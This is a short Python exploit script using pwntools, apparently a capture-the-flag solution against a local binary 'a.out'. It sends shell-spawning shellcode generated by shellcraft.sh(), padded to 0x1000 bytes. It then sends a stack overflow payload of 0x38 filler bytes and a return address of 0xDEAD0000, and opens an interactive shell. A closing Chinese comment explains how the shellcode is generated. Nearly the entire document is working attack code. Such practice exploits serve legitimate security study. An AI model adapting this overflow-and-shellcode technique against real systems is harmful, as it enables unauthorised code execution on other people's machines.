#!/usr/bin/python3
# -*- encoding: utf-8 -*-

from pwn import *

# context.log_level = "debug"
# context.terminal = ["konsole", "-e"]
context.arch = "amd64"

p = process("./a.out")

elf = ELF("./a.out")

p.send(asm(shellcraft.sh()).ljust(0x1000, b"\x00"))

payload = b"A" * 0x38
payload += p64(0xDEAD0000)
p.send(payload)

p.interactive()
#shellcraft.sh() 函数用于生成获取 shell 的 shellcode 的汇编指令，而 asm 函数用于将汇编指令转化为机器码。